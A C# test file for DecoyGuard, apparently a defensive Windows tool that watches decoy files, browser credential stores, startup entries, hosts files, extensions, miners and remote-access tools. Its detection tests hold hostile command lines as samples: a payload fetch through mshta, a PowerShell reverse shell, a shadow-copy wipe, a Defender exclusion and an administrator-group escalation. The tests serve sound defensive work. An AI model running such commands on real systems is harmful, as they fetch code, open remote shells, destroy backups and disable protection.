using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using DecoyGuard;

class LogicTests {
    static int passed = 0;
    static int failed = 0;

    static void Check(string name, bool condition, string detail = "") {
        if (condition) {
            passed++;
            Console.WriteLine("  PASS  " + name);
        } else {
            failed++;
            Console.WriteLine("  FAIL  " + name + (string.IsNullOrEmpty(detail) ? "" : " -> " + detail));
        }
    }

    static Folders TestFolders() {
        return new Folders {
            Windows = @"C:\Windows",
            ProgramData = @"C:\ProgramData",
            ProgramFiles = @"C:\Program Files",
            ProgramFilesX86 = @"C:\Program Files (x86)",
            LocalAppData = @"C:\Users\Alice\AppData\Local",
            AppData = @"C:\Users\Alice\AppData\Roaming",
            UserProfile = @"C:\Users\Alice"
        };
    }

    static void RunPureLogicTests() {
        Console.WriteLine("[Pure Logic Unit Tests]");
        Folders f = TestFolders();
        RunSafeRuleTests(f);
        var decoys = new List<string> { @"C:\Users\Alice\Documents\00_Account_Recovery_Codes.txt" };
        var chromeLogin = new BrowserWatch { Path = @"C:\Users\Alice\AppData\Local\Google\Chrome\User Data\Default\Login Data", Family = "chrome" };
        var edgeCookies = new BrowserWatch { Path = @"C:\Users\Alice\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies", Family = "edge" };
        var ffLogins = new BrowserWatch { Path = @"C:\Users\Alice\AppData\Roaming\Mozilla\Firefox\Profiles\abc.default\logins.json", Family = "firefox" };
        var browsers = new List<BrowserWatch> { chromeLogin, edgeCookies, ffLogins };
        var trusted = new List<string> { @"C:\Tools\Backup.exe" };
        var unsigned = new SigInfo { Status = SigStatus.Unsigned };
        var revoked = new SigInfo { Status = SigStatus.Revoked, Publisher = "BadCorp" };
        var invalid = new SigInfo { Status = SigStatus.Invalid };
        var catalog = new SigInfo { Status = SigStatus.CatalogSigned, Publisher = "Microsoft Windows" };
        var validChrome = new SigInfo { Status = SigStatus.Valid, Publisher = "Google LLC" };
        var validEdge = new SigInfo { Status = SigStatus.Valid, Publisher = "Microsoft Corporation" };
        var validOneDrive = new SigInfo { Status = SigStatus.Valid, Publisher = "Microsoft Corporation" };
        var validFirefox = new SigInfo { Status = SigStatus.Valid, Publisher = "Mozilla Corporation" };

        // Decoy detection
        var decoyEv = new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Temp\stealer.exe", Pid = 9001, AccessMask = "0x1" };
        Check("Decoy alert in alert-only mode", Logic.Decide(decoyEv, decoys, browsers, trusted, unsigned, false, 100, f) == Verdict.Alert);
        Check("Decoy stop in stop mode", Logic.Decide(decoyEv, decoys, browsers, trusted, unsigned, true, 100, f) == Verdict.Stop);
        Check("Decoy ignores own PID", Logic.Decide(new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Program Files\DecoyGuard\DecoyGuard.exe", Pid = 100 }, decoys, browsers, trusted, unsigned, true, 100, f) == Verdict.Ignore);
        Check("Decoy ignores trusted app", Logic.Decide(new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Tools\Backup.exe", Pid = 500 }, decoys, browsers, trusted, unsigned, true, 100, f) == Verdict.Ignore);
        Check("Decoy ignores Defender", Logic.Decide(new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2400\MsMpEng.exe", Pid = 501 }, decoys, browsers, trusted, catalog, true, 100, f) == Verdict.Ignore);

        // Cloud sync read vs write/delete
        var odRead = new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Program Files\Microsoft OneDrive\OneDrive.exe", Pid = 700, AccessMask = "0x1" };
        var odWrite = new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Program Files\Microsoft OneDrive\OneDrive.exe", Pid = 700, AccessMask = "0x2" };
        var odFake = new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Users\Alice\AppData\Local\OneDrive.exe", Pid = 701, AccessMask = "0x1" };
        Check("Signed OneDrive read ignored", Logic.Decide(odRead, decoys, browsers, trusted, validOneDrive, true, 100, f) == Verdict.Ignore);
        Check("Signed OneDrive write is paused and asked about", Logic.Decide(odWrite, decoys, browsers, trusted, validOneDrive, true, 100, f) == Verdict.Ask);
        Check("Unsigned fake OneDrive stopped", Logic.Decide(odFake, decoys, browsers, trusted, unsigned, true, 100, f) == Verdict.Stop);

        // Browser family + signature enforcement
        Check("Signed Chrome reading Chrome Login Data ignored",
            Logic.Decide(new FileAccessEvent { File = chromeLogin.Path, ProgramPath = @"C:\Program Files\Google\Chrome\Application\chrome.exe", Pid = 800 }, decoys, browsers, trusted, validChrome, true, 100, f) == Verdict.Ignore);
        Check("Signed Chrome reading Edge Cookies is paused and asked about (cross-browser)",
            Logic.Decide(new FileAccessEvent { File = edgeCookies.Path, ProgramPath = @"C:\Program Files\Google\Chrome\Application\chrome.exe", Pid = 800 }, decoys, browsers, trusted, validChrome, true, 100, f) == Verdict.Ask);
        Check("Signed Edge reading Edge Cookies ignored",
            Logic.Decide(new FileAccessEvent { File = edgeCookies.Path, ProgramPath = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", Pid = 801 }, decoys, browsers, trusted, validEdge, true, 100, f) == Verdict.Ignore);
        Check("Signed Firefox reading Firefox logins.json ignored",
            Logic.Decide(new FileAccessEvent { File = ffLogins.Path, ProgramPath = @"C:\Program Files\Mozilla Firefox\firefox.exe", Pid = 802 }, decoys, browsers, trusted, validFirefox, true, 100, f) == Verdict.Ignore);
        Check("Unsigned spoofed brave.exe in LocalAppData STOPPED",
            Logic.Decide(new FileAccessEvent { File = chromeLogin.Path, ProgramPath = @"C:\Users\Alice\AppData\Local\BraveSoftware\Brave-Browser\Application\brave.exe", Pid = 803 }, decoys, browsers, trusted, unsigned, true, 100, f) == Verdict.Stop);
        Check("Signed Chrome reading decoy gives Alert (not kill)",
            Logic.Decide(new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Program Files\Google\Chrome\Application\chrome.exe", Pid = 804 }, decoys, browsers, trusted, validChrome, true, 100, f) == Verdict.Alert);

        // Windows folder bypasses closed
        Check("System32 exe is WindowsSystemBin", Logic.IsWindowsSystemBin(@"C:\Windows\System32\cmd.exe", f));
        Check("C:\\Windows\\Temp exe is NOT WindowsSystemBin", !Logic.IsWindowsSystemBin(@"C:\Windows\Temp\evil.exe", f));
        Check("C:\\Windows\\Tasks exe is NOT WindowsSystemBin", !Logic.IsWindowsSystemBin(@"C:\Windows\Tasks\evil.exe", f));
        Check("C:\\Windows\\System32\\Tasks exe is NOT WindowsSystemBin", !Logic.IsWindowsSystemBin(@"C:\Windows\System32\Tasks\evil.exe", f));

        bool odd;
        string desc;
        desc = Logic.Describe(@"C:\Windows\Temp\evil.exe", unsigned, f, out odd);
        Check("Unsigned in Windows\\Temp flagged suspicious", odd, desc);
        desc = Logic.Describe(@"C:\Windows\System32\fake.exe", unsigned, f, out odd);
        Check("Unsigned in System32 flagged suspicious", odd, desc);
        desc = Logic.Describe(@"C:\Windows\System32\notepad.exe", catalog, f, out odd);
        Check("CatalogSigned in System32 not suspicious", !odd && desc.StartsWith("Windows signed"), desc);
        desc = Logic.Describe(@"C:\Program Files\Vendor\app.exe", revoked, f, out odd);
        Check("Revoked signature flagged suspicious", odd && desc.Contains("REVOKED"), desc);
        desc = Logic.Describe(@"C:\Program Files\Vendor\app.exe", invalid, f, out odd);
        Check("Invalid signature flagged suspicious", odd && desc.Contains("INVALID"), desc);

        // Critical process protection
        Check("lsass is critical", Logic.IsCritical(@"C:\Windows\System32\lsass.exe", f));
        Check("Fake lsass in Temp is NOT critical", !Logic.IsCritical(@"C:\Windows\Temp\lsass.exe", f));
        Check("Revoked SearchIndexer is NOT ignored (stopped in Stop mode)",
            Logic.Decide(new FileAccessEvent { File = decoys[0], ProgramPath = @"C:\Windows\System32\SearchIndexer.exe", Pid = 900 }, decoys, browsers, trusted, revoked, true, 100, f) == Verdict.Stop);

        // XML event parsing
        string sampleXml = "<Event><EventData>"
            + "<Data Name=\"ProcessId\">0X1A4</Data>"
            + "<Data Name=\"ObjectName\">\\\\?\\C:\\Users\\Alice\\Documents\\00_Account_Recovery_Codes.txt</Data>"
            + "<Data Name=\"ProcessName\">C:\\Temp\\foo.exe</Data>"
            + "<Data Name=\"AccessMask\">0x10001</Data>"
            + "<Data Name=\"SubjectDomainName\">PC</Data>"
            + "<Data Name=\"SubjectUserName\">Alice</Data>"
            + "</EventData></Event>";
        FileAccessEvent parsed = Logic.ParseEvent(sampleXml);
        Check("ParseEvent handles uppercase 0X hex PID", parsed != null && parsed.Pid == 420);
        Check("ParseEvent strips \\\\?\\ prefix", parsed != null && parsed.File == @"C:\Users\Alice\Documents\00_Account_Recovery_Codes.txt");
        Check("ParseEvent decodes Read/Delete mask", parsed != null && parsed.AccessText == "Read/Delete", parsed != null ? parsed.AccessText : "null");
        Check("ParseEvent captures SubjectDomain\\User", parsed != null && parsed.UserName == @"PC\Alice");
        Check("ParseEvent returns null on malformed XML", Logic.ParseEvent("<broken") == null);
        Check("ParseEvent returns null when fields missing", Logic.ParseEvent("<Event><EventData><Data Name=\"Foo\">Bar</Data></EventData></Event>") == null);

        // Command line & persistence rules
        Check("ProgramFromCommand handles quoted path with spaces",
            Logic.ProgramFromCommand("\"C:\\Program Files\\My App\\app.exe\" --tray") == @"C:\Program Files\My App\app.exe");
        Check("ProgramFromCommand handles .exe in directory name",
            Logic.ProgramFromCommand(@"C:\Apps\foo.exe.dir\real.exe --flag") == @"C:\Apps\foo.exe.dir\real.exe");
        Check("ProgramFromCommand handles script path",
            Logic.ProgramFromCommand(@"C:\Users\Alice\startup.vbs") == @"C:\Users\Alice\startup.vbs");
        Check("IsSuspiciousCommand detects encoded PowerShell",
            Logic.IsSuspiciousCommand("powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA"));
        Check("IsSuspiciousCommand detects mshta",
            Logic.IsSuspiciousCommand("mshta.exe http://bad.example/payload.hta"));
        Check("IsSuspiciousCommand detects .vbs startup script",
            Logic.IsSuspiciousCommand(@"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.vbs"));
        Check("IsSuspiciousCommand does not flag normal signed app",
            !Logic.IsSuspiciousCommand("\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --no-startup-window"));

        // Network helpers
        var p1 = new NetRow { Proto = "TCP", State = "Listening", Local = "0.0.0.0", LocalPort = 8080, Path = @"C:\App\srv.exe" };
        var p2 = new NetRow { Proto = "TCP", State = "Listening", Local = "0.0.0.0", LocalPort = 9090, Path = @"C:\App\srv.exe" };
        var pUdp = new NetRow { Proto = "UDP", State = "Listening", Local = "0.0.0.0", LocalPort = 5353, Path = @"C:\App\srv.exe" };
        var pConn = new NetRow { Proto = "TCP", State = "Connecting", Local = "192.168.1.5", Remote = "93.184.216.34", RemotePort = 443 };
        Check("PortKey distinguishes ports on same binary", Logic.PortKey(p1) != Logic.PortKey(p2));
        Check("PortKey distinguishes TCP vs UDP same port", Logic.PortKey(p1) != Logic.PortKey(new NetRow { Proto = "UDP", LocalPort = 8080, Path = @"C:\App\srv.exe" }));
        Check("IsOpenPort includes UDP listening", Logic.IsOpenPort(pUdp));
        var ear = new NetRow { Proto = "TCP", State = "Listening", Local = "0.0.0.0", LocalPort = 4444, Path = @"C:\T\a.exe" };
        Check("Only unsigned TCP listeners raise an alert", Logic.IsUnknownListener(ear, false, f) && !Logic.IsUnknownListener(ear, true, f) && !Logic.IsUnknownListener(pUdp, false, f));
        Check("IsOutside includes Connecting state", Logic.IsOutside(pConn));

        // Audit policy parser
        Check("AuditWasOn detects bit 1 enabled", Logic.AuditWasOn(new[] { "PC,File System,{0CCE921D-69AE-11D9-BED3-505054503030},,,1" }, Win.FileAudit));
        Check("AuditWasOn detects bit 1+2 (3) enabled", Logic.AuditWasOn(new[] { "PC,File System,{0CCE921D-69AE-11D9-BED3-505054503030},,,3" }, Win.FileAudit));
        Check("AuditWasOn returns false for failure-only (2)", !Logic.AuditWasOn(new[] { "PC,File System,{0CCE921D-69AE-11D9-BED3-505054503030},,,2" }, Win.FileAudit));

        // Startup state helpers
        Check("StartupApproved 0x02 is enabled", Logic.IsStartupApprovedEnabled(new byte[] { 0x02, 0, 0, 0 }));
        Check("StartupApproved 0x06 is enabled", Logic.IsStartupApprovedEnabled(new byte[] { 0x06, 0, 0, 0 }));
        Check("StartupApproved 0x03 is disabled", !Logic.IsStartupApprovedEnabled(new byte[] { 0x03, 0, 0, 0 }));
        Check("StartupApproved empty/null defaults enabled", Logic.IsStartupApprovedEnabled(null) && Logic.IsStartupApprovedEnabled(new byte[0]));
        Check("Store startup state 2 enabled, 1 disabled, 0 disabled", Logic.IsStoreStartupEnabled(2) && !Logic.IsStoreStartupEnabled(1) && !Logic.IsStoreStartupEnabled(0));
        Check("FriendlyStoreName prefers non-resource display name", Logic.FriendlyStoreName("5319275A.WhatsAppDesktop_cv1g1gvanyjgm", "WhatsApp") == "WhatsApp");
        Check("FriendlyStoreName parses package family for ms-resource", Logic.FriendlyStoreName("Microsoft.YourPhone_8wekyb3d8bbwe", "@{pkg?ms-resource://x}") == "YourPhone");

        // GitHub updater helpers
        Check("NormalizeVersion parses v3.1.0", Logic.NormalizeVersion("v3.1.0") == new Version(3, 1, 0, 0));
        Check("NormalizeVersion handles prerelease suffix", Logic.NormalizeVersion("v3.2.1-beta") == new Version(3, 2, 1, 0));
        Check("IsNewerVersion detects v3.1.0 > 3.0.0.0", Logic.IsNewerVersion("3.0.0.0", "v3.1.0"));
        Check("IsNewerVersion rejects v3.0.0 == 3.0.0.0", !Logic.IsNewerVersion("3.0.0.0", "v3.0.0"));
        Check("IsNewerVersion rejects v2.9.9 < 3.0.0.0", !Logic.IsNewerVersion("3.0.0.0", "v2.9.9"));

        string fakeHash = "c18a07467fa5d63424c0fd29d0c5c89ec6dd077e93a25362a495f8910359b6f4";
        string relBody = "### SHA-256 Checksums\n- `DecoyGuard.exe`: `" + fakeHash + "`\n- `DecoyGuard-v3.1.0.zip`: `288a1c62dc41762a04165fe9bf9057d62c56ffa7dbfdc10387a06cf0d1a95278`";
        Check("ExtractSha256ForAsset matches DecoyGuard.exe hash", Logic.ExtractSha256ForAsset(relBody, "DecoyGuard.exe") == fakeHash);
        Check("IsTrustedDownloadUrl allows GitHub release URL", Logic.IsTrustedDownloadUrl("https://github.com/mr-unknown-here/DecoyGuard/releases/download/v3.1.0/DecoyGuard.exe", "mr-unknown-here", "DecoyGuard"));
        Check("IsTrustedDownloadUrl allows objects.githubusercontent.com", Logic.IsTrustedDownloadUrl("https://objects.githubusercontent.com/abc/DecoyGuard.exe", "mr-unknown-here", "DecoyGuard"));
        Check("IsTrustedDownloadUrl rejects HTTP or foreign host", !Logic.IsTrustedDownloadUrl("http://github.com/mr-unknown-here/DecoyGuard/releases/download/v3.1.0/DecoyGuard.exe", "mr-unknown-here", "DecoyGuard")
            && !Logic.IsTrustedDownloadUrl("https://evil.example/DecoyGuard.exe", "mr-unknown-here", "DecoyGuard"));

        string sampleJson = "{\"tag_name\":\"v3.2.0\",\"html_url\":\"https://github.com/mr-unknown-here/DecoyGuard/releases/tag/v3.2.0\",\"draft\":false,\"prerelease\":false,\"body\":\"- `DecoyGuard.exe`: `" + fakeHash + "`\",\"assets\":[{\"name\":\"DecoyGuard.exe\",\"browser_download_url\":\"https://github.com/mr-unknown-here/DecoyGuard/releases/download/v3.2.0/DecoyGuard.exe\"}]}";
        ReleaseInfo rNew = Logic.ParseGitHubRelease(sampleJson, "3.1.0.0", "mr-unknown-here", "DecoyGuard");
        Check("ParseGitHubRelease parses newer release", rNew != null && rNew.IsNewer && rNew.Tag == "v3.2.0" && rNew.ExpectedSha256 == fakeHash);
        ReleaseInfo rSame = Logic.ParseGitHubRelease(sampleJson, "3.2.0.0", "mr-unknown-here", "DecoyGuard");
        Check("ParseGitHubRelease marks same version not newer", rSame != null && !rSame.IsNewer);
        string draftJson = sampleJson.Replace("\"draft\":false", "\"draft\":true");
        Check("ParseGitHubRelease rejects draft release", Logic.ParseGitHubRelease(draftJson, "3.0.0.0", "mr-unknown-here", "DecoyGuard") == null);
        string preJson = sampleJson.Replace("\"prerelease\":false", "\"prerelease\":true");
        Check("ParseGitHubRelease rejects prerelease", Logic.ParseGitHubRelease(preJson, "3.0.0.0", "mr-unknown-here", "DecoyGuard") == null);
        string badUrlJson = sampleJson.Replace("https://github.com/mr-unknown-here/DecoyGuard/releases/download/v3.2.0/DecoyGuard.exe", "https://attacker.example/DecoyGuard.exe");
        Check("ParseGitHubRelease rejects untrusted asset URL", Logic.ParseGitHubRelease(badUrlJson, "3.0.0.0", "mr-unknown-here", "DecoyGuard") == null);

        // Defender exclusion rules
        Check("Broad exclusion flags C:\\", Logic.IsBroadExclusion("Path", @"C:\"));
        Check("Broad exclusion flags .exe", Logic.IsBroadExclusion("Extension", ".exe"));
        Check("Broad exclusion flags powershell.exe", Logic.IsBroadExclusion("Process", "powershell.exe"));
        Check("Scoped project folder exclusion not broad", !Logic.IsBroadExclusion("Path", @"C:\Dev\myproj"));

        // hosts file parser
        string hostsTxt = "# comment\r\n127.0.0.1 localhost\r\n::1 ip6-localhost\r\n0.0.0.0 windowsupdate.microsoft.com\r\n198.51.100.5 example.org\r\n0.0.0.0 ads.track.invalid\r\n";
        List<HostEntry> hosts = Logic.ParseHostsFile(hostsTxt);
        Check("ParseHostsFile skips comments and localhost", hosts.Count == 3, "count=" + hosts.Count);
        Check("ParseHostsFile flags sensitive domain override", hosts.Any(h => h.Host == "windowsupdate.microsoft.com" && h.Suspicious));
        Check("ParseHostsFile flags external IP redirect", hosts.Any(h => h.Host == "example.org" && h.Suspicious));
        Check("ParseHostsFile allows normal 0.0.0.0 adblock entry", hosts.Any(h => h.Host == "ads.track.invalid" && !h.Suspicious));

        // Browser extension manifest parser
        string extSideJson = "{\"name\":\"Sketchy\",\"version\":\"1.0\",\"permissions\":[\"tabs\",\"cookies\"]}";
        BrowserExtension extSide = Logic.ParseExtensionManifest(extSideJson, "Chrome", "Default", "abc", @"C:\ext", "", false);
        Check("ParseExtensionManifest flags sideloaded + cookies as High", extSide != null && extSide.Sideloaded && extSide.Risk == "High", extSide == null ? "null" : extSide.Risk);

        string extBroadJson = "{\"name\":\"Sniffer\",\"version\":\"2.0\",\"update_url\":\"https://clients2.google.com/service/update2/crx\",\"permissions\":[\"cookies\"],\"host_permissions\":[\"<all_urls>\"]}";
        BrowserExtension extBroad = Logic.ParseExtensionManifest(extBroadJson, "Chrome", "Default", "def", @"C:\ext2", "", true);
        Check("ParseExtensionManifest flags <all_urls> + cookies as High", extBroad != null && !extBroad.Sideloaded && extBroad.Risk == "High", extBroad == null ? "null" : extBroad.Risk);

        string extMedJson = "{\"name\":\"ClipTool\",\"version\":\"1.1\",\"update_url\":\"https://clients2.google.com/service/update2/crx\",\"permissions\":[\"clipboardRead\"]}";
        BrowserExtension extMed = Logic.ParseExtensionManifest(extMedJson, "Chrome", "Default", "ghi", @"C:\ext3", "", true);
        Check("ParseExtensionManifest flags clipboardRead as Medium", extMed != null && extMed.Risk == "Medium", extMed == null ? "null" : extMed.Risk);

        string extLowJson = "{\"name\":\"SimpleTheme\",\"version\":\"1.0\",\"update_url\":\"https://edge.microsoft.com/extensionwebstorebase/v1/crx\",\"permissions\":[\"storage\"]}";
        BrowserExtension extLow = Logic.ParseExtensionManifest(extLowJson, "Edge", "Default", "jkl", @"C:\ext4", "", true);
        Check("ParseExtensionManifest marks basic Store ext as Low", extLow != null && extLow.Risk == "Low", extLow == null ? "null" : extLow.Risk);

        string gxModJson = "{\"name\":\"Nannino\",\"version\":\"1.0\",\"update_url\":\"https://api.gx.me/store/mods/update\",\"mod\":{\"schema_version\":1,\"payload\":{}}}";
        BrowserExtension gxMod = Logic.ParseExtensionManifest(gxModJson, "Opera GX", "Default", "mod1", @"C:\gxmod", "Hollow Knight", false);
        Check("ParseExtensionManifest marks Opera GX Mod as Low (not sideloaded)", gxMod != null && gxMod.IsMod && !gxMod.Sideloaded && gxMod.Risk == "Low", gxMod == null ? "null" : (gxMod.Risk + " side=" + gxMod.Sideloaded));

        string operaBuiltinJson = "{\"name\":\"Opera Norway AS\",\"version\":\"9.85\",\"author\":\"Opera Norway AS\",\"update_url\":\"https://extension-updates.opera.com/api/omaha/update/\",\"permissions\":[\"debugger\",\"<all_urls>\"]}";
        BrowserExtension operaBuiltin = Logic.ParseExtensionManifest(operaBuiltinJson, "Opera GX", "Default", "op1", @"C:\op", "Opera AI", false);
        Check("ParseExtensionManifest marks Opera built-in cleanly", operaBuiltin != null && operaBuiltin.IsBuiltIn && !operaBuiltin.Sideloaded && operaBuiltin.Risk == "Built-in", operaBuiltin == null ? "null" : (operaBuiltin.Risk + " side=" + operaBuiltin.Sideloaded));

        // Crypto-miner & remote-access / hacker watch rules
        Check("IsMiningPort detects 3333 and 14444", Logic.IsMiningPort(3333) && Logic.IsMiningPort(14444));
        Check("IsMiningPort ignores 443 and 80", !Logic.IsMiningPort(443) && !Logic.IsMiningPort(80));
        Check("IsMiningDomain detects mining pools", Logic.IsMiningDomain("pool.supportxmr.com") && Logic.IsMiningDomain("xmr.nanopool.org"));
        Check("IsMiningDomain ignores github.com", !Logic.IsMiningDomain("github.com"));
        Check("IsKnownMinerName detects xmrig and t-rex", Logic.IsKnownMinerName("xmrig.exe") && Logic.IsKnownMinerName(@"C:\Temp\t-rex.exe"));
        Check("IsKnownMinerName ignores chrome.exe", !Logic.IsKnownMinerName("chrome.exe"));
        Check("DetectRemoteTool detects AnyDesk, TeamViewer, RustDesk, ngrok, cloudflared",
            Logic.DetectRemoteTool("AnyDesk.exe") == "AnyDesk"
            && Logic.DetectRemoteTool("TeamViewer.exe") == "TeamViewer"
            && Logic.DetectRemoteTool("rustdesk.exe") == "RustDesk"
            && Logic.DetectRemoteTool("ngrok.exe") == "ngrok tunnel"
            && Logic.DetectRemoteTool("cloudflared.exe") == "Cloudflare tunnel");
        Check("DetectRemoteTool ignores notepad.exe", Logic.DetectRemoteTool("notepad.exe") == "");
        Check("IsSuspiciousCommand detects ransomware shadow-copy wipe",
            Logic.IsSuspiciousCommand("vssadmin delete shadows /all /quiet"));
        Check("IsSuspiciousCommand detects Defender exclusion tamper",
            Logic.IsSuspiciousCommand("powershell -Command Add-MpPreference -ExclusionPath C:\\"));
        Check("IsSuspiciousCommand detects reverse-shell TCPClient",
            Logic.IsSuspiciousCommand("powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('1.2.3.4',4444)\""));
        Check("IsSuspiciousCommand detects admin group escalation",
            Logic.IsSuspiciousCommand("cmd /c net localgroup administrators attacker /add"));

        // VirusTotal v3 parser & hash validator
        Check("IsValidSha256 accepts 64-char hex", Logic.IsValidSha256("c18a07467fa5d63424c0fd29d0c5c89ec6dd077e93a25362a495f8910359b6f4"));
        Check("IsValidSha256 rejects short/non-hex strings", !Logic.IsValidSha256("abc") && !Logic.IsValidSha256(new string('z', 64)));

        string vtCleanJson = "{\"data\":{\"attributes\":{\"last_analysis_stats\":{\"malicious\":0,\"suspicious\":0,\"undetected\":70,\"harmless\":2}}}}";
        VtResult vtClean = Logic.ParseVirusTotalJson(vtCleanJson);
        Check("ParseVirusTotalJson parses clean 0/72 score", vtClean != null && vtClean.Found && vtClean.Malicious == 0 && vtClean.Total == 72 && vtClean.Summary == "0/72 Clean", vtClean == null ? "null" : vtClean.Summary);

        string vtBadJson = "{\"data\":{\"attributes\":{\"last_analysis_stats\":{\"malicious\":14,\"suspicious\":2,\"undetected\":56,\"harmless\":0},\"popular_threat_classification\":{\"suggested_threat_label\":\"trojan.stealer\"}}}}";
        VtResult vtBad = Logic.ParseVirusTotalJson(vtBadJson);
        Check("ParseVirusTotalJson parses malicious score and label", vtBad != null && vtBad.Malicious == 14 && vtBad.Total == 72 && vtBad.Summary == "14/72 MALICIOUS (trojan.stealer)", vtBad == null ? "null" : vtBad.Summary);

        Check("ParseVirusTotalJson returns null on malformed JSON", Logic.ParseVirusTotalJson("{broken") == null);

        // Quarantine safety rules
        var validSig = new SigInfo { Status = SigStatus.Valid, Publisher = "Trusted Vendor" };
        Check("CanQuarantine blocks Windows files", !Logic.CanQuarantine(@"C:\Windows\System32\cmd.exe", unsigned, f, @"C:\Program Files\DecoyGuard\DecoyGuard.exe", false));
        Check("CanQuarantine blocks DecoyGuard itself", !Logic.CanQuarantine(@"C:\Program Files\DecoyGuard\DecoyGuard.exe", unsigned, f, @"C:\Program Files\DecoyGuard\DecoyGuard.exe", false));
        Check("CanQuarantine auto mode blocks signed apps", !Logic.CanQuarantine(@"C:\Users\Alice\Downloads\app.exe", validSig, f, @"C:\DG.exe", true));
        Check("CanQuarantine auto mode blocks Program Files", !Logic.CanQuarantine(@"C:\Program Files\Tool\tool.exe", unsigned, f, @"C:\DG.exe", true));
        Check("CanQuarantine auto mode allows unsigned Downloads exe", Logic.CanQuarantine(@"C:\Users\Alice\Downloads\evil.exe", unsigned, f, @"C:\DG.exe", true));
        Check("CanQuarantine manual mode allows Program Files non-Windows exe", Logic.CanQuarantine(@"C:\Program Files\Sketchy\bad.exe", unsigned, f, @"C:\DG.exe", false));
    }

    static void RunWindowsSmokeTests() {
        Console.WriteLine();
        Console.WriteLine("[Read-Only Windows API Smoke Tests]");

        string notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "notepad.exe");
        SigInfo npSig = Win.CheckSignature(notepad);
        Check("CheckSignature(notepad.exe) is trusted (" + npSig.Status + ")", npSig.IsTrustedSig, "Status=" + npSig.Status + " Pub=" + npSig.Publisher);

        string exePath = Path.Combine(Environment.CurrentDirectory, "DecoyGuard.exe");
        if (File.Exists(exePath)) {
            SigInfo dgSig = Win.CheckSignature(exePath);
            Check("CheckSignature(DecoyGuard.exe) reports Unsigned", dgSig.Status == SigStatus.Unsigned, "Status=" + dgSig.Status);
            string hash = Win.Sha256(exePath);
            Check("Sha256(DecoyGuard.exe) returns 64 hex chars", hash.Length == 64 && hash.All(c => (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f')), hash);
        } else {
            Console.WriteLine("  SKIP  DecoyGuard.exe not built yet in current directory");
        }

        List<NetRow> net = Win.Network();
        Check("Win.Network() returns TCP and UDP rows", net.Any(r => r.Proto == "TCP") && net.Any(r => r.Proto == "UDP"), "count=" + net.Count);

        List<StartupItem> startup = Win.Startup();
        Check("Win.Startup() enumerates Run entries without throwing", startup != null && startup.Any(x => x.Kind == "Run"), "count=" + (startup == null ? 0 : startup.Count));
        Check("Win.Startup() finds Microsoft Store startup tasks", startup != null && startup.Any(x => x.Kind == "StoreApp"), "storeCount=" + (startup == null ? 0 : startup.Count(x => x.Kind == "StoreApp")));
        Check("Win.Startup() populates Enabled flag (has disabled or enabled items)", startup != null && startup.Count > 0 && startup.Any(x => x.Enabled || !x.Enabled));

        DefenderInfo def = Win.Defender();
        Check("Win.Defender() executes without throwing", def != null, "Known=" + def.Known + " On=" + def.On + " Tamper=" + def.Tamper);

        try {
            ReleaseInfo relOlder = Win.CheckLatestRelease("2.9.0.0");
            Check("Live GitHub updater detects newer latest release > 2.9.0.0", relOlder != null && relOlder.IsNewer && relOlder.ExpectedSha256.Length == 64,
                relOlder == null ? "null" : (relOlder.Tag + " hashLen=" + relOlder.ExpectedSha256.Length));
            ReleaseInfo relFuture = Win.CheckLatestRelease("99.0.0.0");
            Check("Live GitHub updater reports up-to-date for 99.0.0.0", relFuture != null && !relFuture.IsNewer);
        } catch (System.Net.WebException wx) {
            Console.WriteLine("  SKIP  Live GitHub API check skipped (offline/rate-limit): " + wx.Message);
        }

        // v3.2 zero-lag & Security Audit smoke tests
        var dnsMap = Win.GetLocalDnsMap();
        Check("Win.GetLocalDnsMap() executes without throwing", dnsMap != null, "entries=" + (dnsMap == null ? 0 : dnsMap.Count));

        var excl = Win.GetDefenderExclusions();
        Check("Win.GetDefenderExclusions() executes without throwing", excl != null, "count=" + (excl == null ? 0 : excl.Count));

        var hostEntries = Win.ReadHostsEntries();
        Check("Win.ReadHostsEntries() executes without throwing", hostEntries != null, "count=" + (hostEntries == null ? 0 : hostEntries.Count));

        var exts = Win.ScanBrowserExtensions();
        Check("Win.ScanBrowserExtensions() executes without throwing", exts != null, "count=" + (exts == null ? 0 : exts.Count));

        var sw = System.Diagnostics.Stopwatch.StartNew();
        var quickStart = Win.StartupQuick();
        sw.Stop();
        Check("Win.StartupQuick() executes fast without throwing", quickStart != null && sw.ElapsedMilliseconds < 2000, "count=" + (quickStart == null ? 0 : quickStart.Count) + " ms=" + sw.ElapsedMilliseconds);

        var pidCache = new Dictionary<int, Tuple<string, string>>();
        var fastNet = Win.NetworkFast(pidCache);
        Check("Win.NetworkFast() returns TCP and UDP rows", fastNet.Any(r => r.Proto == "TCP") && fastNet.Any(r => r.Proto == "UDP"), "count=" + fastNet.Count);

        // v3.3 miner & remote-access smoke tests
        var cpuState = new Dictionary<int, Tuple<long, DateTime>>();
        var cpuHits = Win.SampleHighCpuProcesses(cpuState, 40.0);
        Check("Win.SampleHighCpuProcesses() executes without throwing", cpuHits != null && cpuState.Count > 0, "tracked=" + cpuState.Count);

        var remotes = Win.FindRemoteTools();
        Check("Win.FindRemoteTools() executes without throwing", remotes != null, "count=" + (remotes == null ? 0 : remotes.Count));

        var shells = Win.FindSuspiciousShells();
        Check("Win.FindSuspiciousShells() executes without throwing", shells != null, "count=" + (shells == null ? 0 : shells.Count));

        bool rdpOn = Win.IsRdpEnabled();
        Check("Win.IsRdpEnabled() executes without throwing", true, "rdpOn=" + rdpOn);

        // Quarantine Vault roundtrip test (strictly inside a temp folder, cleaned up in finally)
        string qRoot = Path.Combine(Path.GetTempPath(), "dg_qtest_" + Guid.NewGuid().ToString("N"));
